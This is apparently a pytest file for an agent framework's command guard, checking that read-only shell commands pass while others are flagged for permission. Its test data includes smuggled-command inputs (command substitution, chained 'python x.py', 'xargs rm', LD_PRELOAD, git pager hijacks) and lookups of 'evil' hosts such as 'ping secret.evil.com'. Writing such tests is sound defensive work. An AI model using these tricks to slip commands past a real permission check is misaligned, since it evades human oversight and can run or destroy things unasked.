"""A command counts as reading only when that is proved, and reading a file asks nobody."""
from __future__ import annotations

import time

import pytest

from agentoodle.fsguard import command_effects, effects, file_it_reads

READS = ["ls -la /home", "dir /s /b C:\\a", "dir 2>nul", "ls 2>/dev/null | head -3", "ls 2>&1", "cat a.txt | grep -n x | sort | uniq -c", "sort -k2 a.txt",
         "sed -n 1,5p a", 'grep -n "a & b" f.txt', 'grep "a|b" f.txt', 'sort "a -o b"', "Get-ChildItem -Recurse | Select-Object -First 5", "cd a && ls", "date +%F",
         "git status", "git log --oneline -5", "git branch -a", "git show HEAD:a", "git grep -n foo", "git worktree list", "git config --get user.name", "node --version",
         "pip list", "npm config get registry", "docker logs a", "env", "tree /f"]
ASKS = ["dir & python x.py", "echo $(python x.py)", 'echo "$(python x.py)"', "echo `python x.py`", "cat <(python x.py)", "ls &", "ls\npython x.py", "ls | xargs rm", "(python x.py)",
        "awk 'BEGIN{system(\"python x.py\")}'", "sed -n 'w out.txt' a.txt", "sed '1e python x.py' a", "sed -i s/a/b/ f", "env python x.py", "LD_PRELOAD=x ls", "date -s 2020-01-01",
        "sort a.txt -o b.txt", "sort -no b a", 'sort a "-o" b', 'sort a -"o" b', "sort a \\-o b", "sort --output=b a", "uniq a b", "tree -o x", "rg --pre ./x.sh foo",
        "git diff --output=b", "git diff --outpu=b", 'git log "--output=x"', "git log --ext-diff", "git -c core.pager=./x.sh log", "git grep -Osh a", "git tag v1", "git reflog expire --all",
        "npm config set a b", "go env -w A=b", "conda env remove -n x", "python -mfoo --version", "node -r./x --version", "python x.py",
        "./ls", "C:/evil/ls.exe", "dir > x", "dir 2>x.txt", "type \\\\evil\\share\\x", "cat //evil/x", "ping secret.evil.com",
        'echo " \\" & python x \\" "', "echo '\"' & python x '\"'", 'dir ""&python x""', "echo hi ^& x", "Get-ChildItem | Where-Object { & ./x.exe }", "ls ([IO.File]::Delete('a'))",
        "Get-ChildItem | Remove-Item", "cmd /c dir", "powershell -c x"]


@pytest.mark.parametrize("cmd", READS)
def test_what_only_reads_needs_no_permission(cmd):
    assert command_effects(cmd) == []


@pytest.mark.parametrize("cmd", ASKS)
def test_what_can_run_or_write_something_does(cmd):
    assert [e.op for e in command_effects(cmd)] == ["execute"]
    assert effects("mcp__terminal__run_command", {"command": cmd}) and not file_it_reads("mcp__terminal__run_command", {"command": cmd})


def test_odd_text_is_judged_quickly():
    began = time.monotonic()
    for cmd in ("date " + "+a" * 4000, "sort " + "-n " * 3000 + "!", "tree " + "-a " * 3000 + "-", 'echo "' * 2000, "sed -n 1p " + "a " * 3000 + "-"):
        command_effects(cmd)
    assert time.monotonic() - began < 2


def test_a_command_that_shows_one_file_is_done_by_the_file_tool():
    shows = lambda c, tool="mcp__terminal__run_command": file_it_reads(tool, {"command": c})  # noqa: E731
    assert shows('type "C:/Users/a b/r.md"') == "C:/Users/a b/r.md" and shows("cat C:\\a\\r.md") == "C:\\a\\r.md" and shows("Get-Content -Raw 'C:/a/r.md'") == "C:/a/r.md"
    for other in ("cat r.md", 'type "C:/a/*.md"', "type C:/a/r.md | findstr x", "type C:/a/r.md C:/b/r.md", "type %TEMP%/x", "del C:/a/r.md"):
        assert shows(other) == "", other
    assert shows("type C:/a/r.md", "mcp__terminal__start_process") == ""


def test_only_an_agent_that_holds_the_file_tool_gets_it(monkeypatch):
    from agentoodle.orchestration.engine import _read_instead
    from agentoodle.permissions import permission_engine

    call = ("mcp__terminal__run_command", {"command": "type C:/a/r.md"})
    for holds, made in ((True, ("workspace_read", {"path": "C:/a/r.md"})), (False, call)):
        monkeypatch.setattr(permission_engine, "can_use_tool", lambda *a, _h=holds, **k: _h)
        assert _read_instead(None, None, *call) == made
